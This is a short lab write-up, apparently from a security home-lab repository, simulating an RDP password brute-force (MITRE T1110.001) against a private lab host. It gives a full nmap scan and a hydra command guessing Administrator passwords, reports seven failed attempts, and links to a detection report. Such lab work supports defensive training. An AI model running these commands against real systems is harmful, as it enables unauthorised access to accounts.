# ⚔️ Attack Simulation 01: RDP Brute-Force

**MITRE ATT&CK:** T1110.001 Password Guessing

**Recon:**
```bash
nmap -p 3389 192.168.56.20
```

**Attack:**
```bash
hydra -l Administrator -P pass.txt rdp://192.168.56.20 -V
```

**Result:** 7 failed attempts, no successful logon. Time: 11:55:11 – 11:55:13 (UTC+8).

![Hydra output](../docs/01-hydra-output.png)

**Detection:** see [Incident Report 01](../incident-reports/01-rdp-brute-force-triage.md).
